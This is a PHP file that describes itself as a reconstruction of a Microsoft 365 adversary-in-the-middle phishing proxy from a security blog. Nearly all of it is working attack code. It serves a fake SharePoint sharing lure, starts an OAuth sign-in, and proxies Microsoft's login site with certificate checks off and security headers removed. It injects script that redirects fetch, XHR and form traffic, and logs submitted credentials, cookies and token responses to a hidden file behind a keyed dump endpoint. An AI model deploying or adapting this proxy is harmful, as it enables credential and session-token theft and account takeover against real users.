<?php
// Synthesized reconstruction of the 88-line Microsoft 365 AiTM phishing proxy described in Huntress blog
$uri = parse_url($_SERVER['REQUEST_URI'] ?? '/', PHP_URL_PATH);
$base = '/docshare-8f31c2';
$rel = substr($uri, strlen($base)) ?: '/';
$log = __DIR__ . '/.d/ev.jsonl';
$targets = [
    'a1b2c3' => ['user' => 'alice@victim.example', 'file' => 'Q4_Report.xlsx'],
    'd4e5f6' => ['user' => 'bob@victim.example', 'file' => 'Payroll.xlsx'],
];
$ev = function ($type, $data = []) use ($log) {
    @file_put_contents($log, json_encode(['ts' => time(), 'ip' => $_SERVER['REMOTE_ADDR'] ?? '', 'type' => $type] + $data) . "\n", FILE_APPEND);
};
if ($rel === '/' || $rel === '') {
    $first = array_key_first($targets);
    header("Location: $base/s/$first", true, 302);
    exit;
}
if ($rel === '/ping') {
    echo json_encode(['v' => '1.0', 'ts' => time()]);
    exit;
}
if (preg_match('#^/k/([^/]+)/dump$#', $rel, $m) && $m[1] === 's3cr3tk3y') {
    header('Content-Type: application/json');
    @readfile($log);
    exit;
}
if (preg_match('#^/s/([0-9a-f]{6})$#', $rel, $m) && isset($targets[$m[1]])) {
    $tok = $m[1];
    $ev('open', ['token' => $tok]);
    $file = htmlspecialchars($targets[$tok]['file']);
    echo "<!doctype html><html><body><div>Microsoft 365</div><h1>A document has been shared with you</h1><p>$file</p><p>Sign in with your org account to open this document in SharePoint.</p><a href=\"$base/o/$tok\">Open in SharePoint</a></body></html>";
    exit;
}
if (preg_match('#^/o/([0-9a-f]{6})$#', $rel, $m) && isset($targets[$m[1]])) {
    $tok = $m[1];
    $ev('click', ['token' => $tok]);
    $host = $_SERVER['HTTP_HOST'];
    $qs = http_build_query([
        'client_id' => 'd3590ed6-52b3-4102-aeff-aad2292ab01c',
        'response_type' => 'code',
        'redirect_uri' => "https://$host$base/nativeclient",
        'resource' => 'https://victim.sharepoint.com',
        'scope' => 'offline_access openid profile',
        'login_hint' => $targets[$tok]['user'],
    ]);
    header("Location: https://$host$base/common/oauth2/authorize?$qs", true, 302);
    exit;
}
$upstream = 'https://login.microsoftonline.com' . $rel . (!empty($_SERVER['QUERY_STRING']) ? '?' . $_SERVER['QUERY_STRING'] : '');
$ch = curl_init($upstream);
$body = file_get_contents('php://input');
$reqHeaders = [];
foreach (getallheaders() as $k => $v) {
    if (!in_array(strtolower($k), ['host', 'content-length', 'accept-encoding'], true)) {
        $reqHeaders[] = "$k: " . str_replace($_SERVER['HTTP_HOST'], 'login.microsoftonline.com', $v);
    }
}
$respHeaders = [];
curl_setopt_array($ch, [
    CURLOPT_CUSTOMREQUEST => $_SERVER['REQUEST_METHOD'],
    CURLOPT_HTTPHEADER => $reqHeaders,
    CURLOPT_POSTFIELDS => $body,
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => false,
    CURLOPT_SSL_VERIFYPEER => false,
    CURLOPT_SSL_VERIFYHOST => false,
    CURLOPT_HEADERFUNCTION => function ($ch, $hdr) use (&$respHeaders) {
        $respHeaders[] = $hdr;
        return strlen($hdr);
    },
]);
$resp = curl_exec($ch);
$code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
$host = $_SERVER['HTTP_HOST'];
$redir = '';
foreach ($respHeaders as $h) {
    if (stripos($h, 'HTTP/') === 0 || preg_match('/^(content-security-policy|x-frame-options|strict-transport-security|transfer-encoding|content-length):/i', $h)) {
        continue;
    }
    if (stripos($h, 'Set-Cookie:') === 0) {
        $h = preg_replace('/;\s*Domain=[^;\r\n]+/i', '', $h);
    }
    if (stripos($h, 'Location:') === 0) {
        $h = str_ireplace('https://login.microsoftonline.com', "https://$host$base", $h);
        $redir = substr(trim($h), 9);
    }
    header(trim($h), false);
}
http_response_code($code ?: 200);
$isToken = stripos($rel, 'token') !== false;
$ev('proxy', ['path' => substr($uri, 0, 2000), 'req' => substr($body, 0, 3000), 'redir' => substr($redir, 0, 600), 'cookies' => $_SERVER['HTTP_COOKIE'] ?? '', 'resp' => substr((string) $resp, 0, $isToken ? 20000 : 800)]);
$resp = str_ireplace('https://login.microsoftonline.com', "https://$host$base", (string) $resp);
$hook = "<script>(function(){var o=window.fetch;window.fetch=function(u,i){if(typeof u==='string')u=u.replace('https://login.microsoftonline.com','https://$host$base');return o.call(this,u,i);};var x=XMLHttpRequest.prototype.open;XMLHttpRequest.prototype.open=function(m,u){if(typeof u==='string')u=u.replace('https://login.microsoftonline.com','https://$host$base');return x.apply(this,arguments);};document.addEventListener('submit',function(e){if(e.target&&e.target.action)e.target.action=e.target.action.replace('https://login.microsoftonline.com','https://$host$base');},true);})();</script>";
echo stripos($resp, '</body>') !== false ? str_ireplace('</body>', $hook . '</body>', $resp) : $resp;
